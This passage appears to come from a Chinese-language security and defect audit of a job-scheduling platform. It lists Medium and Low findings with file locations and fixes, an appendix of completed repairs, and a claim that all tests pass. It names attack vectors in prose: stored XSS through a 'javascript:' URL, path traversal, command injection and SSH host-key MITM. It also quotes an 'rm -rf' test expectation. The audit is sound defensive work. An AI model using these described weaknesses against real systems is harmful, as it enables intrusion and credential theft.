- **证据**：load() 无请求序号/Abort；render 用 `document.getElementById('jobs-table'/'workers-table')`；cleanup 只清定时器不取消在途请求；workers 还以过期列表覆盖全局 store.workers（影响工作台选机）。
- **分析**：5s 轮询与用户筛选/翻页乱序响应旧覆盖新；快速往返导航时旧实例迟到响应清空并重绘新页面表格。
- **修复**：闭包 host + 请求序号丢弃过期响应。

### M-20 gitee_url 无协议校验 → 存储型 XSS（需管理员植入）
- **位置**：`api_app/schemas.py:122-124`；`api_app/routes/system.py:68-69`；`static/landing.html:92`；`static/js/ui.js:224-230`
- **证据**：ContactIn.gitee_url 仅 str，后端只 strip；landing 页对游客 `node.href=url`；ui.js 联系弹窗同样直接 href。
- **分析**：可存 `javascript:` URL，点击即源内执行脚本。type=url 输入框因按钮 onclick 提交不触发原生校验。需管理员权限植入，故 Medium。
- **修复**：后端限定 http/https + 前端白名单。

### M-21 邀请页剪贴板/吊销无错误处理
- **位置**：`static/js/pages/login.js:96-100、129-132、138-141`
- **证据**：「复制链接」`clipboard.writeText` 无 try/catch（内网 HTTP 非安全上下文 navigator.clipboard 为 undefined → 未处理拒绝、零反馈）；「吊销」API 错误静默吞掉不刷新；「生成邀请」剪贴板失败跳过 load()，新码已创建却不展示。
- **修复**：三处包 try/catch + 降级展示；生成后先 load。

### M-22 首次 WS 状态推送后「状态变更」时间线卡片永久消失
- **位置**：`static/js/pages/jobDetail.js:327-336、215-217、272-286`
- **证据**：onJob 调 renderDetails（clear(detailGrid)）但不调 renderTimeline（仅 loadJob 调）。
- **修复**：onJob 补调 renderTimeline。

### M-23 【工程】retention 5 个测试未跟上「必须指定建模机」规则
- **位置**：`tests/test_retention.py:32-37`；`services/job_service.py:33-35`
- **证据**：`_job` 用 `preferred_worker_id=None` 建任务，create 现在直接 `ValueError("必须指定建模机")`。
- **修复**：测试改为指定 worker（产品规则正确，测试过时）。

---

## 五、Low（14 项）

| # | 位置 | 缺陷 | 修复 |
|---|---|---|---|
| L-1 | `db/repositories/pairing.py:78-87` + `core/worker.py:89-91` | 注册码版本白名单 any 匹配，声明 `"*"`（Agent 默认配置即 `["*"]`）或夹带未授权版本即可核销受限码。gateway.py:295-305 强制 caps=授权范围兜底，实际危害限于「错误机器消耗受限码」 | offered 每个版本都须被 allowed 覆盖（all），拒绝 `"*"` 通过受限码 |
| L-2 | `db/repositories/jobs.py:227` | `waiting_seconds` 把 int 的 enqueue_ms 传给 `_aware`（期望 datetime）→ 调用即 AttributeError；grep 确认当前无调用方，地雷死代码 | `_aware(_to_dt(row.enqueue_ms))` |
| L-3 | `worker_agent/runtime.py:106-108` | Windows 上 chmod 0o600 不产生 ACL 限制，含 SSH 密码与 worker_key 的 config.json 对本机其他用户可读（注释已知晓未补救） | icacls/SetSecurityInfo 收紧为仅当前用户，或 DPAPI 加密敏感字段 |
| L-4 | `cli/server.py:71-73` | --init-db 把完整 DSN（可含密码）写进日志文件与控制台 | 只输出方言/host/库名，或脱敏 userinfo |
| L-5 | `servers.py:229` | `str(raw.get("password") or "")`：YAML 未加引号的 `00123`→83→"83"（八进制）、`0`/`no`→""、`true`→"True"，密码静默失真；空串再被 executor.py:76 转 None 走无口令认证。port/timeout 的 `or 22/60` 同理吞 falsy | password 非 str 直接报错提示加引号；用 `raw.get("password","")` |
| L-6 | `api_app/routes/ws.py:70` | since_seq 在 accept 前 `int()` 无 try/except 无 ge=0，`?since_seq=abc` 以服务器异常中断握手 | 捕获 ValueError 以 4xxx 关闭并钳制 >=0 |
| L-7 | `api_app/routes/ws.py:123-127` | WS 取消 suppress 一切异常后无条件回 cancel_requested，终态/DB 故障时前端显示「取消中」假象且服务端无痕迹 | 失败回 error 帧或真实结果，并记录日志 |
| L-8 | `cli/server.py:117-125、131-134` | --reload 走 `_reload_app→get_settings()`，丢弃 --data-dir/--database-url/--servers/--log-level CLI 覆盖，静默连错库/同步错建模机 | _reload_app 复用 main 的覆盖（环境变量或模块级保存） |
| L-9 | `engine/executor.py:74`（steps.py:156、375 同） | SSH AutoAddPolicy 盲信主机密钥 + 明文密码，路径上 MITM 可冒充建模机收取 SSH 口令 | RejectPolicy + 预置 known_hosts（或首连指纹确认落盘） |
| L-10 | `services/uploads.py:145-151` | `read_upload` 相对 CWD 读（`Path(job_id)/rel_path`）且 rel_path 未清洗；当前无调用方，未来接线即穿越读 | 改 `settings.job_upload_dir(job_id)/sanitize_rel_path(...)` + containment，或删除死代码 |
| L-11 | `static/js/ws.js:60-66` + `api_app/routes/ws.py:73-78` | close 忽略 event.code：任务被删/无权（4004）仍按退避无限重连；jobDetail 无 onError，用户零提示 | 4004 等永久拒绝停止重连并提示 |
| L-12 | `static/js/pages/workbench.js:118、123、205` | UI 宣称「目录拖拽会保留相对路径」，实际 dataTransfer.files 不递归目录（无 webkitGetAsEntry），目录条目被 .java 过滤整体丢弃 | 实现目录遍历传相对路径，或删改文案 |
| L-13 | `tests/test_platform_prepare.py:42` | 期望 `rm -rf` 不带引号，而 platform.py:175 已有意加引号（行为改进），测试未更新 | 更新断言为带引号形式 |
| L-14 | `docs/ARCHITECTURE.md:80、87` | 文档仍描述已不存在的 `engine/config.py` 与 `api.py` 门面（现为 session.py）；`__pycache__` 残留 api/cli/tool_cli/classnames/config 旧 .pyc（无残留 import，已 grep 证实） | 更新文档、清理旧 .pyc |

---

## 六、已检查且认为无问题的主要方面

- **产品硬规则**：「必须指定建模机」在创建层（job_service.py:33-35、routes/jobs.py:104）与调度层（`_pick_worker` 严格只匹配 preferred、无改派，scheduler.py:330-348）均正确落实；失联重排队保留 preferred_worker_id，不改派。
- **排队排序**：priority desc → enqueue_ms asc；登录用户优先由服务端强制（routes/jobs.py:98），客户端值被忽略。
- **认证基础**：PBKDF2-SHA256 12 万次迭代+随机盐+恒时比较；session token 熵 256bit；改密/重置/禁用全吊销会话；Cookie HttpOnly+SameSite=Lax；最后管理员保护。
- **任务越权（IDOR）**：jobs 全部路由经 ensure_accessible，游客/用户/管理员按 owner_user_id 隔离；cancel/retry/logs/results/download 均先鉴权；浏览器 WS 握手/轮询/取消均复查权限。
- **SQL**：全参数化、分页 ge/le 边界、keyword LIKE 无注入；ULID 业务主键；SQLite WAL+busy_timeout+进程内写锁；JSON 泛型列跨库。
- **管理员接口**：users/workers 变更/pairing-codes/contact 写/cleanup-prefixes 写/jobs 删除/docs 均挂 require_admin。
- **凭据处理**：SSH 密码不出现在 API 响应（打码/DB 只存 secret_ref）；worker_key 256bit、Agent 注册码 80bit、pairing.consume 条件更新原子核销；HMAC 用 compare_digest 恒时比较且有过期检查。
- **前端 XSS 面**：日志/文件名/用户名/错误消息全部经 el() textContent 渲染，无 innerHTML 用户数据插值点（M-20 的 href 是唯一例外）。
- **其它**：重连指数退避无风暴；zip 打包固定条目名无 zip slip；包前缀清理白名单校验严格；PowerShell 单引号转义正确；yaml 全 safe_load；logbus 按任务隔离、落库失败隔离。

---

## 七、修复优先级建议

1. **P0（安全，先修）**：C-1/C-2（任意文件读写 + 命令注入，游客/配对用户可触发）；H-11/H-12（凭据与注册码公开泄漏）；H-13（管理员遏制失效）；H-18/M-2（协议签名覆盖 + 强制 wss）。
2. **P1（并发与状态机红线）**：C-3/C-4/H-14/H-19（释放/重排前确认执行端已停 + detach 校验归属 + 回调代际隔离——建议一并设计「节点占用-任务代际」统一修复）；H-1/H-4/H-5（竞态泄漏、CANCELING 收敛、cancel_requested 清理）。
3. **P2（执行正确性）**：H-6/H-7（超时与产物正向确认，杜绝假成功）；H-8/H-9/H-10/M-13/M-17（资源与进程管理）；H-2/H-3/M-3（Agent 重连与线程模型）。
4. **P3（工程与体验）**：H-20/M-23/L-13（测试基建，先让 CI 变绿才能守住以上修复）；H-15/H-16/M-18/M-19（前端日志与状态）；其余 Medium/Low 按表推进。

> 审查为只读，未修改任何源码；按仓库约定未创建 commit。修复时请遵循 ARCHITECTURE.md 的改动纪律（engine/* 改动须保 session 五函数返回值结构、test_log_sink/test_execution 通过、双平台命令拼法集中在 platform.py）。

---

## 附录：修复状态（2026-12-08 当日完成）

全部 61 项已修复，全量 pytest **248/248 通过**（含新增 20 个回归测试）。
实施计划与设计决策见 `docs/superpowers/plans/2026-12-08-defect-fixes.md`。

| 编号 | 状态 | 修复方式（摘要） |
|---|---|---|
| C-1 | ✅ | sanitize 剥根段/盘符/拒冒号段；新增 safe_join（resolve+is_relative_to）用于 store_uploads 与 gateway/runtime 全部 blob 通道 |
| C-2 | ✅ | Linux 命令一律 shlex.quote；class_parser 文件名回退须为合法 Java 标识符，否则拒收 |
| C-3 | ✅ | 超时先 cancel 执行端；仅当 is_running 为假才释放节点，否则由新巡检 _release_stale_workers 在其停止后释放 |
| C-4 | ✅ | on_finished/on_lost/_fail_job 先条件迁移成功再守卫式 detach（WHERE current_job_id==job_id） |
| H-1 | ✅ | _start_job 迁移失败同事务回滚占用；increment_attempt 移到成功之后；另有巡检兜底自愈 |
| H-2 | ✅ | gateway 顶替会话继承 current_job_id/pending_blob/result_bytes；Agent 结果经活动连接发送、断线等重连补发 |
| H-3 | ✅ | outbox 改 asyncio.Queue + call_soon_threadsafe，pump 纯协程可取消，断线期间队列保留 |
| H-4 | ✅ | CANCELING 纳入巡检/超时/on_lost；失联按取消意图收敛为 CANCELED，不重排 |
| H-5 | ✅ | transition 到 QUEUED 统一重置 cancel_requested=False |
| H-6 | ✅ | _send_and_wait 返回 (output, completed)，超时判失败；ant 结果须 BUILD SUCCESSFUL 正向确认（Windows 按命令数计数） |
| H-7 | ✅ | collect 关键产物（ClassInfo.ser、create_*_Table.sql）任一失败即步骤失败 |
| H-8 | ✅ | exec 通道 stderr 线程并发读 + try/finally 关闭 channel |
| H-9 | ✅ | linux_toolkit 接收 --encoding，按编码读源码并给 ant 传 -Dencoding；local_backend 透传 task.extra |
| H-10 | ✅ | Windows taskkill /T /F、Linux start_new_session+killpg；cancel 主动杀树；Popen 赋值加锁+启动后复查取消 |
| H-11 | ✅ | settings.redact_dsn 去 userinfo，public_dict 使用 |
| H-12 | ✅ | 配对 note 只留注册码尾 4 位 |
| H-13 | ✅ | 密钥认领拒绝停用节点；心跳 CASE 不覆盖停用/cleaning；停用路由同步 drop_session |
| H-14 | ✅ | 探测回写改 set_status_if_idle（WHERE current_job_id IS NULL 且非 cleaning） |
| H-15 | ✅ | REST 历史追平后以最大 seq 初始化 socket.lastSeq；appendLine 按 seq 去重兜底 |
| H-16 | ✅ | 前端 REST 循环翻页追平再连 WS（服务端 backlog 上限保留，见计划遗留说明） |
| H-17 | ✅ | Agent blob.begin 校验 job_id==current_job 且 ^[A-Za-z0-9_-]+$，路径 safe_join |
| H-18 | ✅ | sign_job 增 payload_sig（全业务字段规范化 JSON）；新 Agent 强制校验；job.cancel 加签。**旧 Agent 需升级才获得内容防篡改** |
| H-19 | ✅ | DISPATCHING 宽限重排前查 is_running 并 cancel；ssh_backend 回调按 token 代际过滤，_forget 只清自己代际 |
| H-20 | ✅ | 边界测试改干净子进程运行，不再 purge 本进程 sys.modules |
| M-1 | ✅ | Hub：WorkerStatus.CLEANING 原子占用（FK 约束下弃用 token 方案，见计划 D8 修订）；Agent：_cleanup_busy 忙标志拒单 |
| M-2 | ✅ | Agent 本地持久化最近 500 个已执行 job_id，接单前查重 |
| M-3 | ✅ | 拒单/忙/签名无效一律回 job.result(ok=False)；gateway 增加 ERROR 帧处理 |
| M-4 | ✅ | blob.end 归属以 pending 内 job_id 为准 + _owns 校验 |
| M-5 | ✅ | register 拒空/纯空格密码，最小 8 位 |
| M-6 | ✅ | retention 先写事务内条件删行（复查终态）再删文件 |
| M-7 | ✅ | delete_terminal 先删行后删文件；文件失败记警告交孤儿清扫，不再半删除报错 |
| M-8 | ✅ | 回传 blob 单文件/单任务累计配额（复用 settings），超限删文件判任务失败 |
| M-9 | ✅ | 邀请码 token_urlsafe(16)（≥128bit）+ 默认 7 天有效期；login/register 进程内滑动窗口限流 |
| M-10 | ✅ | safe_join 用 is_relative_to（带路径边界）；盘符/根段剥离 |
| M-11 | ✅ | transition 按实际当前状态（Core SELECT 绕过 ORM 缓存）校验领域跃迁 |
| M-12 | ✅ | 迁移改 inspector 判存在性，真实错误上抛阻止版本推进 |
| M-13 | ✅ | linux_toolkit SIGTERM→SystemExit 走清理；build 开始清扫残留 tmp* |
| M-14 | ✅ | 提示符命中后 0.3s 静默确认，再来数据则继续等 |
| M-15 | ✅ | 首批探测 utf-8/gbk 后增量解码器流式解码 |
| M-16 | ✅ | 下载器 connect 加 timeout=10/banner_timeout=15/auth_timeout=15 |
| M-17 | ✅ | 锁内 pid 跨平台判活（Windows OpenProcess，禁 os.kill(pid,0)），死锁自动接管 |
| M-18 | ✅ | loadJob 快照比较（updated_at/终态保护），旧数据不回写 |
| M-19 | ✅ | 请求序号丢弃迟到响应 + 闭包 host 渲染 + cleanup aborted；store.workers 同受保护 |
| M-20 | ✅ | 后端 ContactIn 校验 http(s)；前端 ui.js/landing.html href 协议白名单 |
| M-21 | ✅ | 剪贴板三处 try/catch+降级提示；生成先 load；吊销失败 toast |
| M-22 | ✅ | onJob 补调 renderTimeline |
| M-23 | ✅ | retention 测试指定建模机；状态跃迁改走合法路径（经 RUNNING） |
| L-1 | ✅ | pairing 逐版本 all 校验；"*" 视为接受授权范围（caps 仍强制为授权范围） |
| L-2 | ✅ | waiting_seconds 用 _aware(_to_dt(enqueue_ms)) |
| L-3 | ✅ | Windows save_config 后 icacls 去继承仅授当前用户（best-effort） |
| L-4 | ✅ | --init-db 日志输出脱敏 DSN |
| L-5 | ✅ | YAML password 非字符串直接报错提示加引号（现有 yaml 已核对为带引号） |
| L-6 | ✅ | since_seq accept 后解析校验，非法 error+close(4000)，钳制 ≥0 |
| L-7 | ✅ | WS 取消失败回 error 帧并记日志 |
| L-8 | ✅ | --reload 把 CLI 覆盖经 WIND_MODELING_* 环境变量传给子进程 |
| L-9 | ✅ | TOFU：platform.tofu_connect，平台侧 data/ssh_known_hosts 首连记录、之后 RejectPolicy 校验；库层缺省行为不变 |
| L-10 | ✅ | 删除死代码 read_upload |
| L-11 | ✅ | close 4004/4000 停止重连并 onError 提示 |
| L-12 | ✅ | 实现 webkitGetAsEntry 递归目录拖拽，relPath 随 multipart filename 上传 |
| L-13 | ✅ | shlex.quote 对安全路径不加引号，原断言自然通过 |
| L-14 | ✅ | ARCHITECTURE.md 更新（session.py/去 config.py）；清理 5 个无主旧 .pyc |

**额外修复（审查之外）**：`WindchillSFTPUploader` 缺 port 参数导致非 22 端口建模机上传必失败——已补 port 传递。

**新增回归测试**：tests/test_security_fixes.py（17 个）+ tests/test_scheduler.py 新增 3 个（取消竞态回滚、取消后重试可成功、CANCELING 失联收敛）。
